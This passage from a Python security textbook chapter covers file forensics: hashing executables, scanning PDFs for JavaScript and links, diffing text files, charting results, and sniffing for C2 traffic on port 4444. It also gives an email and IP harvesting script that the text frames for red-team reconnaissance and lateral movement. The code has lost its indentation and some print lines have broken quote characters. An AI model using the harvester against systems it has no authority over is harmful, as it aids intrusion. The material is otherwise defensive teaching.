Through file analysis, cybersecurity experts can detect anomalies, such as unexpected file formats or suspicious code, and investigate them further to determine if they pose a threat. This process may involve examining file metadata, reverse engineering executable files, and analyzing file contents to identify patterns or signatures associated with known malware or attack vectors. Furthermore, file analysis can aid in understanding the tactics, techniques, and procedures used by cybercriminals, enabling organizations to develop targeted and effective defense strategies.

In summary, file analysis is a vital aspect of cybersecurity that enhances the ability to identify and respond to potential cyber threats. By thoroughly examining digital files and understanding their behavior, cybersecurity professionals can proactively defend against malicious activities and maintain the security of digital assets in an increasingly interconnected world.

[Types of file analysis](#contents.xhtml_sc3_291a)

Let us take a look at the different types of file analysis:

*   Static analysis: This type of analysis examines a file without actually executing it. Static analysis involves inspecting the file’s metadata, source code, file format, embedded resources, and binary structures to identify suspicious patterns, known malware signatures, or potential vulnerabilities.
*   Dynamic analysis: In contrast to static analysis, dynamic analysis involves executing the file within a controlled environment, such as a sandbox, to observe its behavior and interactions with the system. This approach helps identify runtime anomalies, malicious activities, network connections, and any changes made to the system or other files.

    For example:

    *   Cuckoo Sandbox: An open-source, automated malware analysis system that allows users to execute suspicious files in an isolated environment and observe their behavior, including system modifications, network connections, and potentially malicious activities.
    *   FireEye Dynamic Threat Intelligence (DTI): A cloud-based dynamic analysis tool that detects, analyses, and blocks advanced malware and zero-day exploits by executing files in a secure environment and analyzing their behavior.
*   Behavioral analysis: This type of analysis focuses on understanding the actions and intentions of a file, such as its interactions with the operating system, other processes, and the network. Behavioral analysis can reveal the tactics, techniques, and procedures employed by malware or threat actors, enabling cybersecurity professionals to develop targeted defense strategies.

    For example:

    *   Sysinternals Process Monitor (ProcMon): A Windows-based tool that provides real-time monitoring of file system, registry, and process/thread activity, allowing users to observe the behavior of running processes and identify potential anomalies.
    *   Wireshark: A widely used network protocol analyzer that captures and analyzes network traffic in real-time, enabling users to understand a file’s network behavior and identify any malicious communication patterns.
    *   Fiddler: A web debugging proxy that captures and analyzes HTTP(S) traffic between a computer and the internet, allowing users to observe the behavior of web applications and investigate potential security issues.
*   Heuristic analysis: Heuristic analysis employs algorithms and rules to identify potentially malicious files based on their characteristics and behavior patterns. This method allows for the detection of previously unknown malware or threats that may not have a known signature.
*   Code analysis: Code analysis, which can be either static or dynamic, involves examining the source code or disassembled binary of a file to identify vulnerabilities, malware, or other malicious content. Static code analysis checks for coding errors, security issues, and compliance with coding standards, while dynamic code analysis monitors the code’s execution to detect runtime anomalies and security issues.
*   Signature-based analysis: This type of analysis relies on comparing the file’s attributes, such as hashes or code patterns, with a database of known malware signatures or indicators of compromise. Signature-based analysis can quickly identify known threats but may not be effective against new or modified malware.

By combining these different types of file analysis, cybersecurity professionals can obtain a comprehensive understanding of a file’s nature, behavior, and potential risks, enabling them to take appropriate action to protect digital assets and maintain the security of computer systems.

[File metadata](#contents.xhtml_sc2_292a)

File metadata extraction is an important process that can provide valuable insights into a file’s properties and history. By understanding the file’s metadata, users can gain a better understanding of the file’s origin, purpose, and any modifications that have taken place since its creation.

[Analyzing executables](#contents.xhtml_sc3_293a)

Extracting metadata and calculating hash values can help identify suspicious or malicious files by comparing their properties and hash values against known threats or a whitelist of safe files. Additionally, the hash values can be used to verify the integrity of downloaded files, ensuring that they have not been tampered with during transmission.

So, we are going to write a Python script that can extract metadata from executable files (EXE):

1.  import  os
2.  import time
3.  import  hashlib
4.  import magic
5.  import  argparse

7.  # Argument parsing
8.  parser = argparse.ArgumentParser(description="Analyze file metadata and generate hashes.")
9.  parser.add_argument('-f', '--file', type=str, required=True, help="Path to the file to be analyzed.")
10.  args = parser.parse_args()

12.  file_path = args.file

14.  # Metadata extraction
15.  file_size = os.path.getsize(file_path)
16.  file_creation_time = time.ctime(os.path.getctime(file_path))
17.  file_modification_time = time.ctime(os.path.getmtime(file_path))

19.  # File type identification
20.  magic_obj = magic.Magic()
21.  file_type = magic_obj.from_file(file_path)

23.  # Hash calculation
24.  def  get_hash(file_path, algorithm):
25.  with open(file_path, 'rb') as f:
26.  file_data = f.read()

28.  return algorithm(file_data).hexdigest()
29.  md5_hash = get_hash(file_path, hashlib.md5)
30.  sha1_hash = get_hash(file_path, hashlib.sha1)

32.  sha256_hash = get_hash(file_path, hashlib.sha256)
33.  # Print results
34.  print(f"File Size: {file_size} bytes»)
35.  print(f"File Creation Time: {file_creation_time}")
36.  print(f"File Modification Time: {file_modification_time}")
37.  print(f"File Type: {file_type}")
38.  print(f"MD5 Hash: {md5_hash}")
39.  print(f"SHA-1 Hash: {sha1_hash}")
40.  print(f"SHA-256 Hash: {sha256_hash}")

In the above code, we first install the necessary modules (pip install python-magic) and then we import the necessary modules from line 1 to line 5, which are hashlib: This module provides a collection of secure hash and message digest algorithms, which are used to calculate the MD5, SHA-1, and SHA-256 hash values of the input file. magic: The magic module is used for file type identification. It determines the file’s type by examining its contents, providing a more reliable identification than relying on file extensions.

From lines 7 to 12, we set up argument parsing using argparse and retrieve the file path from the command-line arguments. From lines 14 to 17, we extract the file size using os.path.getsize and extract the file creation time using os.path.getctime and time.ctime: and extract the file creation time using os.path.getctime and time.ctime. From lines 19 to 21, we identify the file type using the magic library.

From lines 23 to line 31, we define a function get_hash to calculate the hash value of a file. Then, we calculate the MD5, SHA-1, and SHA-256 hash values using the get_hash function and finally print the results:

![](images/Figure_11.1.png)

Figure 11.1: Extract Metadata from EXE files (Results)

As we see in [Figure 11.1](#ch11.xhtml_fig11-1), we have the file size, creation, and modification time, and all file hashes, such as MD5 – SHA-1 and SHA-256.

[Analyzing PDF files](#contents.xhtml_sc2_294a)

Malicious PDF files pose a significant risk to computer systems and networks, as cybercriminals can use them to deliver malware, steal sensitive data, or compromise user privacy. The widespread use and popularity of Portable Document Format (PDF) make it a common target for attackers, who leverage the format’s features and vulnerabilities to create malicious documents that can bypass security measures and exploit unsuspecting users.

The following are the risks associated with malicious PDF files:

*   Exploiting vulnerabilities: Cybercriminals often create malicious PDF files that exploit known vulnerabilities in PDF readers or rendering engines. These vulnerabilities may enable attackers to execute arbitrary code on the victim’s system, allowing them to take control of the device, install malware, or exfiltrate sensitive data.
*   Embedded scripts and objects: PDF files can contain embedded scripts, such as JavaScript or Flash objects, which can be used to perform malicious actions when the document is opened. These scripts may be designed to exploit vulnerabilities in the PDF reader, steal sensitive data, or redirect the user to malicious websites.
*   Social engineering attacks: Malicious PDF files can be used in social engineering attacks, where victims are tricked into opening the document under the guise of legitimate content, such as invoices, contracts, or reports. Once the document is opened, the embedded malicious code or scripts are executed, compromising the user’s system or stealing sensitive information.
*   Phishing: Attackers may use malicious PDF files in phishing campaigns, where victims receive an email with a seemingly legitimate PDF attachment. When the user opens the attachment, they may be directed to a fake login page designed to steal their credentials, or the PDF may silently execute malicious code on their system.
*   Obfuscation and evasion: Malicious PDF files can be crafted to evade detection by security software, using techniques such as encryption, obfuscation, or steganography to hide their malicious content. This makes it more difficult for antivirus programs or other security tools to identify and block malicious documents.

In conclusion, malicious PDF files present a significant risk to users and organizations, as they can be used to deliver various types of cyberattacks, from exploiting vulnerabilities to conducting social engineering and phishing campaigns. It is essential for users to remain vigilant when handling PDF files from unknown sources and for organizations to implement robust security measures, such as keeping software up-to-date, using security software, and training employees to recognize potential threats.

There are many tools to analyze PDF files, such as PDFID, PeePDF or PDF-Parser. Refer to the following figure for reference:

![](images/Figure_11.2.png)

Figure 11.2: PeePDF tool

There are many online articles showing how to use those tools to analyze malicious PDF files. Before we start building our script, we need to understand a PDF’s structure.

The structure of a PDF file can be quite complex, but we are going to explain the basic components. If you are interested to know more about the PDF components, you can see this chapter references. The main components of a PDF file are the following:

*   Header: The first line of a PDF file is a header containing the version of the PDF specification to which the file complies. For example, a PDF 1.7 file starts with “%PDF-1.7”.
*   Body: The body contains the objects that make up the content of the PDF file. This includes text, images, annotations, and so on. Each object is numbered and indexed for easy reference.
*   Cross-reference table: After the body of the PDF file, there is a cross-reference table that gives the byte offset of each object from the start of the file. This allows PDF readers to quickly find and access the objects.
*   Trailer: The trailer of a PDF file contains a pointer to the cross-reference table and other special objects, as well as information about the file, such as the number of objects, the file’s ID, and encryption information if the file is encrypted.
*   EOF marker: The file ends with an end of file (EOF) marker.

Malicious content in PDF files can be concealed in various parts of the file structure due to the complexity and flexibility of the PDF format.

*   JavaScript: JavaScript code can be embedded in PDF files for legitimate reasons, such as interactive forms or dynamic content. However, it can also be used to exploit vulnerabilities or perform malicious actions. JavaScript can be embedded in various parts of a PDF, including form fields, annotations, and actions (which are scripts that are executed in response to certain events, such as opening the document).
*   Embedded files: PDFs can contain embedded files, which could be malicious executables or scripts. An attacker could use social engineering to trick the user into opening the embedded file.
*   Rich media content: PDFs can embed multimedia content, such as Flash. Vulnerabilities in these multimedia formats can be exploited to run malicious code.
*   Actions: Besides JavaScript, PDFs support many types of actions, such as launching applications or opening websites. These can be abused to perform malicious actions when a certain event occurs (like when the document is opened).
*   Obfuscation techniques: Malicious content can be hidden using various obfuscation techniques, such as encoding or encryption. For example, a malicious script could be split into parts and scattered throughout the document or encoded in a way that makes it hard to detect without executing the script.
*   XFA forms: These XML-based forms can also contain JavaScript and are another place where malicious code can be hidden.

![](images/Figure_11.3.png)

Figure 11.3: PDFID tool

The PDFID tool, as shown in [Figure 11.3](#ch11.xhtml_fig11-3), is a software utility designed to analyze PDF files for suspicious characteristics and contents. Developed with security professionals and analysts in mind, PDFID helps in identifying potentially harmful PDFs by scanning and reporting on the use of certain elements within a PDF file that are often exploited by malware authors. This includes but is not limited to, JavaScript, various forms of embedded files, and actions that could trigger malicious behavior when the PDF is opened. By providing a quick overview of a PDF’s structure and the presence of such elements, PDFID plays a crucial role in the initial phase of PDF document analysis and security assessments, aiding in the decision-making process regarding the safety of opening or further analyzing a PDF file.

We will explain the PDFID output to understand what we need from our script:

*   endobj: This keyword marks the end of a PDF object in the file. Each object starts with obj and ends with endobj.
*   stream/endstream: These keywords are used to encapsulate data for complex objects within a PDF. Between stream and endstream can be image data, font data, or other binary data.
*   OpenAction: This is a type of action in a PDF file that is performed automatically when the document is opened. It might be used to go to a specific page, play a sound, or execute JavaScript.
*   /AA: This stands for additional actions. It is used to specify actions that are to be taken in response to various trigger events, such as opening the page, closing the page, clicking a button, and so on.
*   AcroForm: This is a key used in PDF files that contain interactive forms. The AcroForm dictionary contains entries that can define the appearance and behavior of the form fields.
*   JBIG2Decode: This is a filter method used to decode monochrome (black and white) image data that has been encoded using the JBIG2 standard. It is used for high-quality compression of scanned pages.
*   EmbeddedFile: This keyword is used to reference a file that has been embedded within the PDF. This could be any type of file, such as a spreadsheet, another PDF, or even a malicious executable.
*   XML Forms Architecture (XFA): It is a key used in PDF files that contain XFA forms, which are a more modern and flexible alternative to AcroForms. XML data rather than PDF objects define XFA forms.

We are going to start building our script. We are going to split our code into two sections for a better explanation:

1.  import  os
2.  import  time
3.  import  hashlib
4.  import  magic
5.  import  argparse
6.  import  PyPDF2

8.  def  extract_pdf_metadata(file_path):
9.  with  open(file_path, 'rb') as f:
10.  pdf_reader = PyPDF2.PdfFileReader(f)
11.  metadata = pdf_reader.getDocumentInfo()
12.  num_pages = pdf_reader.getNumPages()
13.  text = ""
14.  links = []
15.  javascript_objects = []
16.  flash_objects = []

18.  for  i in range(num_pages):
19.  page = pdf_reader.getPage(i)
20.  text  += page.extractText()
21.  annotations = page.get('/Annots', [])
22.  if  isinstance(annotations, PyPDF2.generic.IndirectObject):
23.  annotations = annotations.getObject()

25.  if  isinstance(annotations, list):
26.  for  annot in annotations:
27.  action = annot.getObject().get('/A')
28.  if  action:
29.  action_resolved = pdf_reader.getObject(action)
30.  if  action_resolved.get('/URI'):
31.  uri = action_resolved.get('/URI')
32.  links.append(uri)

34.  # Check for JavaScript objects
35.  if  page.get('/AA'):
36.  for  key, value in page.get('/AA').items():
37.  if  key == '/JS' or key == '/JavaScript':
38.  javascript_objects.append(value)

We have imported our necessary modules, we are already familiar with (argparse, os and, time) modules in additional we have imported.

*   hashlib: This is a Python module used for working with cryptographic hash functions. Hash functions take an input (or message) and return a fixed-size string of bytes, typically a digest that is unique (or near-unique) to each unique input. It is commonly used for data integrity checks, password storage, and digital signatures. The hashlib module includes support for several hash algorithms such as SHA1, SHA224, SHA256, SHA384, SHA512, and MD5.
*   magic: This is a Python package that wraps the libmagic file type identification library. It can be used to identify the type of data contained in a file by looking at the file’s content and/or its extension rather than just the extension itself. This can be useful for ensuring that a file’s content matches its stated type.
*   PyPDF2: This is a Python library used for manipulating PDF files. It can extract text, metadata, and bookmarks from PDFs, split and merge PDFs, and add, modify, or delete annotations and form fields in PDFs. It is a powerful tool for working with PDF files in Python. However, it has some limitations, such as not being able to extract images or other media from PDFs or process encrypted PDFs.

In our script, hashlib is used to generate cryptographic hashes of the file, magic is used to identify the type of the file, and PyPDF2 is used to extract metadata and other information from the file if it is a PDF.

In line 8, it defines a new function called extract_pdf_metadata. This function takes one argument, file_path, which is the path to the PDF file that we want to analyze. In line 9, it opens the file located at file_path in binary mode (rb) for reading. The with statement ensures the file is properly closed after it is no longer needed. We create a PdfFileReader object from the PyPDF2 module. This object will allow us to interact with the PDF file and extract information from it.

In lines 11 and 12, we retrieve the metadata of the PDF file. Metadata can include information such as the author, title, and creation date of the document and get the number of pages in the PDF document.

From line 13-18 it initializes empty variables for storing the document’s text content, any links found within the document, any JavaScript objects, and any Flash objects. Then, it starts a loop that will iterate over each page in the PDF document.

In lines 19 and 20, we get the current page of the document, extract the text from the current page, and add it to the text variable. In line 21, it retrieves any annotations from the current page. Annotations can include things like links, comments, or form fields.

Lines 22 and 23 check if the annotations are stored as an IndirectObject, which is a reference to an object stored elsewhere in the PDF file. If they are, it retrieves the actual annotation objects.

Lines 25-32 iterate over the annotations. If an annotation has an associated action (/A) and that action is a URI (that is, a link), it adds the link to the links list.

These lines also check if the current page has any associated actions (/AA). If it does, it iterates over these actions. If an action is a JavaScript (/JS or /JavaScript), it adds the JavaScript to the javascript_objects list. This means an array containing multiple objects, where each object can hold multiple properties and values, as shown:

1.  # Check for Flash objects
2.  if page.get('/RichMedia'):
3.  for rich_media in page.get('/RichMedia'):
4.  if rich_media.get('/RichMediaSettings'):
5.  if rich_media.get('/RichMediaSettings').get('/FlashVars'):
6.  flash_objects.append(rich_media)

8.  try:
9.  outlines = pdf_reader.getOutlines()
10.  except:
11.  outlines = "No outlines found"

13.  return metadata, num_pages, text, outlines, links, javascript_objects, flash_objects

15.  # Argument parsing
16.  parser = argparse.ArgumentParser(description="Analyze file metadata and generate hashes.")
17.  parser.add_argument('-f', '--file', type=str, required=True, help="Path to the file to be analyzed.")
18.  args = parser.parse_args()

20.  file_path = args.file

22.  # File type identification
23.  magic_obj = magic.Magic()
24.  file_type = magic_obj.from_file(file_path)

26.  if  'PDF'  in file_type:
27.  metadata, num_pages, text, outlines, links, javascript_objects, flash_objects = extract_pdf_metadata(file_path)

29.  if metadata is  not  None:
30.  print("PDF Metadata:")
31.  for key, value in metadata.items():
32.  print(f"{key}: {value}")
33.  else:
34.  print("No metadata found.")

36.  print("\nNumber of pages:", num_pages)

38.  print("\nText content:")
39.  print(text)

41.  print("\nOutlines:")
42.  print(outlines)

44.  print("\nLinks:")
45.  for link in links:
46.  print(link)

48.  print("\nJavaScript objects:")
49.  for js_object in javascript_objects:
50.  print(js_object)

52.  print("\nFlash objects:")
53.  for flash_object in flash_objects:
54.  print(flash_object)

56.  else:
57.  print("This script currently only supports PDF file metadata extraction.")

From lines 2 to 6, first check for Flash objects in the PDF document and then check if the current page has any RichMedia annotations. RichMedia annotations are used to embed multimedia content like Flash or sound files. If there are any RichMedia annotations, this line starts a loop that will iterate over each of them. Finally, check if the current RichMedia settings include any FlashVars. FlashVars are used to pass parameters to a Flash object.

Starting from line 8, it starts a try block. The code within this block will attempt to execute, and if it encounters an error, it will instead execute the code in the associated except block. Then, it tries to get any outlines from the PDF document. Outlines are used to provide a table of contents or other navigational aids. Then the rest we return the outputs.

Now, let us start to execute our script towards two PDF files. The first file was created by Metasploit. The second file is one of the scam PDF files we receive every day in our mailbox. Refer to the following figure:

![](images/Figure_11.4.png)

Figure 11.4: PDF Metadata Script (Metasploit PDF)

As we see in [Figure 11.4](#ch11.xhtml_fig11-4), no metadata or text information was found. The PDF file contains one single page.

Outlines: This section provides information about the structure of the PDF file. In this case, it appears to be showing a hierarchy of sections or chapters, similar to a table of contents. The first level includes a section called 'Local Disk' which has a sub-section called 'js.txt'. It appears that 'js.txt' is associated with a specific location in the PDF (indicated by the page number and coordinates), but 'Local Disk' is not associated with a specific location (its page object is NullObject). As we see in [Figure 11.5](#ch11.xhtml_fig11-5), it is a different output:

![](images/Figure_11.5.png)

Figure 11.5: PDF Metadata Script (Scamming PDF)

When analyzing a PDF document, especially for security purposes, it is crucial to examine various elements that could indicate the document’s nature and intentions. Below are some key findings from an analysis of a specific PDF file, which highlight critical aspects of its content and structure:

*   PDF metadata: The metadata provides information about the PDF file itself, including who created it, what software was used to produce it, and when it was created and modified. In this case, the PDF was authored by l8hom created using Microsoft Office Word, and produced using version “3.0.0.M10 (5.0.0.M6)”. The creation and modification dates are also provided.
*   Number of pages: This PDF file consists of one page.
*   Text content: The text content appears to be a phishing scam posing as a message from Amazon Customer Service. It states that there was a problem charging the reader’s card for an Amazon Prime membership and that the membership benefits are currently suspended. It then prompts the reader to update their card information by following a provided link, with a warning that failing to do so will result in the cancellation of their Amazon Prime membership.
*   Outlines: The empty list indicates that there are no outlines or table of contents entries in the PDF.
*   Links: The PDF contains two identical links, which presumably lead to a fake Amazon login page where the reader is expected to input their card information. The fraudster behind the scam would then be able to capture this information for malicious purposes. This analysis reveals that the PDF file is likely part of a phishing scam.

[Analyzing TXT files](#contents.xhtml_sc2_295a)

Analyzing text (.txt) files specifically can be very important as they are commonly used and can contain valuable information. Text files can hold configuration settings, logs, code, and other critical data. Unauthorized modifications to these files could lead to system instability, vulnerabilities, or leaks of sensitive information. In the context of penetration testing, red teaming, and forensics, analyzing text files can help in identifying misconfigurations, evidence of compromise, data exfiltration, and much more.

*   Malware analysis: Malicious software often makes subtle changes to system files. By comparing the current files with known good copies (baseline), you can identify unexpected changes. Furthermore, knowing the hash of a malicious file can help you identify and block the same piece of malware if it reappears on your network.
*   Incident response and forensics: After a security incident, it’s crucial to understand what happened, including what was modified in the system. The ability to compare files pre- and post-incident helps to identify the extent of the incident and recover from it.

We are going to build our script, which will do a file comparison between two TXT files and show the difference in terms of the content of the files:

1.  import argparse
2.  import hashlib
3.  import difflib

5.  def  file_hash(file_path):
6.  hasher = hashlib.sha256()
7.  with open(file_path, 'rb') as f:
8.  for chunk in iter(lambda: f.read(4096), b''):
9.  hasher.update(chunk)
10.  return hasher.hexdigest()

12.  def  compare_files(file_path1, file_path2):
13.  if file_hash(file_path1) == file_hash(file_path2):
14.  print(f"Files {file_path1} and {file_path2} are identical.»)
15.  else:
16.  print(f"Files {file_path1} and {file_path2} are different.»)
17.  with open(file_path1, 'r', encoding='utf-8', errors='ignore') as file1, \
18.  open(file_path2, 'r', encoding='utf-8', errors='ignore') as file2:
19.  file1_lines = file1.readlines()
20.  file2_lines = file2.readlines()

22.  for line in difflib.unified_diff(file1_lines, file2_lines, fromfile='File1', tofile='File2', lineterm=''):
23.  print(line)

25.  # Argument parsing
26.  parser = argparse.ArgumentParser(description="Compare files.")
27.  parser.add_argument('-f', '--files', nargs='+', required=True, help="Paths to the files to be compared.")
28.  args = parser.parse_args()

30.  # Compare all provided files
31.  for i in range(len(args.files) - 1):
32.  compare_files(args.files[i], args.files[i + 1])

We have imported the necessary modules, which are the hashlib module, which provides various hashing algorithms, and the difflib module, which provides utilities for comparing sequences, including files. From lines 5 to 10, we created a function that calculates the SHA256 hash of a file and creates a SHA256 hash object from the hashlib module. We open the file specified by file_path in binary mode for reading and assign it to the variable f. The with statement ensures that the file is properly closed after use.

*   For chunk in iter(lambda: f.read(4096), b’’):: It iterates over the file in chunks of 4096 bytes using the iter function. The lambda function calls f.read(4096) repeatedly until it returns an empty b’’ byte string, indicating the end of the file. Then, we update the hash object with each chunk of data read from the file and return the hexadecimal representation of the computed hash digest.
*   From 12 to line 23, we created another function that compare_files that takes two file paths (file_path1 and file_path2) as arguments. This function compares the content of two files. To make sure the files are different, it compares the SHA256 hashes of file_path1 and file_path2 using the file_hash function, and we print a message indicating whether the files are identical or not and if their hashes match or not.
*   with open(file_path1,  'r', encoding='utf-8', errors='ignore') as file1, \: This line opens file_path1 in text mode for reading and assigns it to the variable file1\. The with statement ensures that the file is properly closed after it is used. The encoding='utf-8' argument specifies the character encoding to use, and errors='ignore' specifies that any encoding errors should be ignored. Then we open file_path2 in text mode for reading and assign it to the variable file2.
*   We use the difflib.unified_diff function to compare the lines of file1_lines and file2_lines. And highlights the differences between the two files.
*   print(line): This line prints each line of the unified diff output from line 25 to line 32.
*   for i in range(len(args.files) - 1):: This line iterates over the range of indices from 0 to the length of args.files minus 1\. Then we compare_files function with the current file path args.files[i] and the next file path args.files[i + 1] as arguments.

Now, we are going to execute our script, as shown:

![](images/Figure_11.6.png)

Figure 11.6: TXT file comparison script

As we see the results, we have executed our script to compare the content of two TXT files. The results are shown as follows:

*   (--- File1) (+++ File2) indicate the names of the files being compared. "File1" refers to "info.txt" and "File2" refers to "info1.txt".
*   (sdgfdgfrdgf) indicates that the line in question is identical in both files.
*   The "-" symbol indicates that the line is present in the first file but not in the second file, while the "+" symbol indicates that the line is present in the second file but not in the first file. In this case, the email address has changed from "yehia.elghaly@cc.com" to "yehia.elghaly@pp.com".
*   (192.168.1.1) indicates that the line in question is present in both files and is identical...etc

The diff output helps visualize the differences between the two files by showing the lines that have been added, removed, or changed.

Information gathering is the main gate to access any system or network. During any penetration testing or red teaming, we always identify many TXT or log files being left there without encryption, and looking for email addresses or other VLAN’s IP’s will be useful for information gathering and lateral movement and further exploitation. Also, in read teaming saving and effort by quickly searching through large volumes of data to identify potentially relevant information for further investigation. So, we are going to build a script that uses a regular expression to find email addresses and IPs inside files, as shown:

1.  import re
2.  import os
3.  import argparse
4.  from colorama import Fore, Style

6.  def  search_pattern(file_path, pattern):
7.  with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
8.  file_content = f.read()
9.  matches = re.findall(pattern, file_content)
10.  return matches

12.  # Argument parsing
13.  parser = argparse.ArgumentParser(description="Search for patterns in a file.")
14.  parser.add_argument('-f', '--file', required=True, help="Path to the file to search.")
15.  args = parser.parse_args()

17.  file_path = args.file

19.  # Email address pattern
20.  email_pattern = r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b'
21.  email_matches = search_pattern(file_path, email_pattern)
22.  print(f"Email addresses found:")
23.  for match in email_matches:
24.  print(Fore.GREEN + match + Style.RESET_ALL)

26.  # IP address pattern
27.  ip_pattern = r'\b(?:[0-9]{1,3}\.){3}[0-9]{1,3}\b'
28.  ip_matches = search_pattern(file_path, ip_pattern)
29.  print(f"\nIP addresses found:")
30.  for match in ip_matches:
31.  print(Fore.BLUE + match + Style.RESET_ALL)

import re: This line imports the re module, which supports regular expressions. We created a function named search_pattern that takes two arguments: file_path and pattern. This function searches for a given pattern within a file. Then, it opens the file specified by file_path in text mode for reading and assigns it to the variable f. The encoding='utf-8’ argument specifies the character encoding to use, and errors='ignore' specifies that any encoding errors should be ignored. We use the re.findall() function to find all occurrences of the specified pattern in the file_content. It returns a list of matching patterns and returns the list of matches found in the file.

We used email_pattern = r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b': which defines a regular expression pattern for matching email addresses. email_matches = search_pattern(file_path, email_pattern): This line calls the search_pattern function with the file_path and email_pattern as arguments and assigns the returned list of matches to the email_matches variable. Finally, it prints a message indicating that email addresses are found. We used ip_pattern = r'\b(?:[0-9]{1,3}\.){3}[0-9]{1,3}\b': This line defines a regular expression pattern for matching IP addresses. Then, we call the search_pattern function with the file_path and ip_pattern as arguments and assign the returned list of matches to the ip_matches variable. Finally, it prints a message indicating that IPs are found. Print(Fore.BLUE + match + Style.RESET_ALL): This line prints each IP address in blue color using Fore.BLUE. Style.RESET_ALL is used to reset the text color back to the default. Let us execute our script, as shown:

![](images/Figure_11.7.png)

Figure 11.7: TXT file pattern searching script

As we see in [Figure 11.7](#ch11.xhtml_fig11-7), it searches for all email address and IPs inside the TXT file and print out the results which will save time if we do it manually.

[Data visualization](#contents.xhtml_sc2_296a)

Python’s data visualization libraries, such as Matplotlib and Seaborn, can be utilized to create charts, graphs, and visual representations of forensic data. Visualization aids in presenting findings, identifying patterns, and communicating complex information effectively. We will create a Python script using Matplotlib module which can be found in the references to visualize the previous scripts we have created.

We will create a script that will visualize the TXT file pattern searching script. We have extracted emails and passwords and are going to put them on Elegant Visualizations:

1.  import matplotlib.pyplot as plt

3.  def  create_email_domain_chart(emails):
4.  domains = {}
5.  for email in emails:
6.  domain = email.split('@')[1]
7.  domains[domain] = domains.get(domain, 0) + 1

9.  # Create a bar chart
10.  plt.bar(domains.keys(), domains.values())
11.  plt.xlabel('Email Domains')
12.  plt.ylabel('Count')
13.  plt.title('Email Domain Distribution')
14.  plt.show()

16.  def  create_ip_address_chart(ip_addresses):
17.  # Create a pie chart
18.  plt.pie(ip_addresses.values(), labels=ip_addresses.keys(), autopct='%1.1f%%')
19.  plt.title('IP Address Distribution')
20.  plt.axis('equal')
21.  plt.show()

23.  def  main():
24.  emails = [
25.  'yehia.elghaly@gmail.com',
26.  'yehia.elghaly@cc.com',
27.  'admin@admin.com',
28.  'root@root.net'
29.  ]

31.  ip_addresses = {
32.  '192.168.1.1': 1,
33.  '172.176.1.121': 1,
34.  '192.168.4.4': 1,
35.  '192.166.222.222': 1
36.  }

38.  create_email_domain_chart(emails)
39.  create_ip_address_chart(ip_addresses)

41.  if __name__ == '__main__':
42.  main()

We imported the Matplotlib module, a library for creating animated and interactive visualizations in Python.

We create the first function and the purpose of this function is to create a bar chart that visualizes the distribution of email domains.domain = email.split('@')[1]: This line extracts the domain part of the email address by splitting it at the @ symbol and selecting the second element of the resulting list (index 1). domains[domain] = domains.get(domain, 0) + 1: This line increments the count of the domain in the domains dictionary. From line 10 to line 14 we used (plt.labels) that creates a bar chart using the bar function from pyplot and then displays the plot on the screen.

We create the second function which create_ip_address_chart that takes a dictionary of IP addresses and their counts (ip_addresses) as input. It takes the values of the ip_addresses dictionary (which represents the counts) as the sizes of the pie slices, the keys (which represent the IP addresses) as the labels for each slice, and autopct='%1.1f%%' formats the percentage display on each slice.

![](images/Figure_11.8.png)

Figure 11.8: TXT file pattern searching visualizations script

As we see in [Figure 11.8](#ch11.xhtml_fig11-8), email and IPs has been showed in charts and show percentage of how many IPs has been shown.

1.  import matplotlib.pyplot as plt

3.  def  create_diff_chart(added_lines, removed_lines, modified_lines):
4.  # Create a bar chart
5.  labels = ['Added', 'Removed', 'Modified']
6.  values = [added_lines, removed_lines, modified_lines]

8.  plt.bar(labels, values)
9.  plt.xlabel('Change Type')
10.  plt.ylabel('Number of Lines')
11.  plt.title('File Differences')
12.  plt.show()

14.  def  main():
15.  added_lines = 1
16.  removed_lines = 3
17.  modified_lines = 0

19.  create_diff_chart(added_lines, removed_lines, modified_lines)

21.  if __name__ == '__main__':
22.  main()

Another code script to visualize is the file comparison data output. You can modify the added_lines, removed_lines, and modified_lines variables to reflect the actual counts based on the provided data. For the given data, there is 1 line added, 3 lines removed, and 0 lines modified. Adjust these values accordingly and run the script to visualize the differences using the bar chart.

[Network forensics](#contents.xhtml_sc2_297a)

Using Python in network forensics offers several advantages and makes the process more efficient and flexible. Here are some reasons why Python is useful in network forensics:

*   Automation: Python enables automation of repetitive tasks in network forensics. With its extensive libraries and modules, Python can be used to write scripts that automate various tasks such as packet capture, data extraction, analysis, and reporting. This saves time and effort by reducing manual work and increasing the overall efficiency of the investigation process.
*   Packet manipulation: Python libraries like Scapy provide powerful packet manipulation capabilities. It allows you to create, send, receive, and analyze network packets, making it easier to examine the content and headers of packets for forensic analysis. Python’s flexibility allows you to customize packet analysis based on your specific requirements.

In summary, Python’s automation capabilities, packet manipulation libraries, integration options, extensive libraries, ease of use, and community support make it a valuable tool for network forensics. Its versatility allows forensic analysts to efficiently analyze network traffic, perform data extraction, and automate repetitive tasks, ultimately enhancing the effectiveness of network forensic investigations.

For example, let us create a scenario that is investigating a cybercrime incident, and we suspect a specific IP is being communicated to C2 through web protocol. also, we are going to investigate whether there is any PowerShell communication through port 4444\. So, we need to create a script that can capture a packet from a specific IP address and listen to the port, and when port 80,443 is captured, it is highlighted with red, and port 4444 is highlighted with blue.

1.  from scapy.all import sniff, IP, TCP
2.  from termcolor import colored

4.  def  process_packet(packet):
5.  if packet.haslayer(IP) and packet.haslayer(TCP):
6.  src_ip = packet[IP].src
7.  dst_ip = packet[IP].dst
8.  src_port = packet[TCP].sport
9.  dst_port = packet[TCP].dport

11.  if src_port == 80  or dst_port == 80:
12.  src_port = colored(src_port, 'red')
13.  dst_port = colored(dst_port, 'red')
14.  elif src_port == 443  or dst_port == 443:
15.  src_port = colored(src_port, 'red')
16.  dst_port = colored(dst_port, 'red')
17.  elif src_port == 4444  or dst_port == 4444:
18.  src_port = colored(src_port, 'blue')
19.  dst_port = colored(dst_port, 'blue')

21.  print(f"Source IP: {src_ip}\tSource Port: {src_port}")
22.  print(f"Destination IP: {dst_ip}\tDestination Port: {dst_port}")
23.  print()

25.  def  main():
26.  # Sniff packets on the network interface ‘eth0’ with a filter for IP address 192.168.180.128
27.  sniff(iface='eth0', filter='host 192.168.180.128', prn=process_packet)

29.  if __name__ == '__main__':
30.  main()

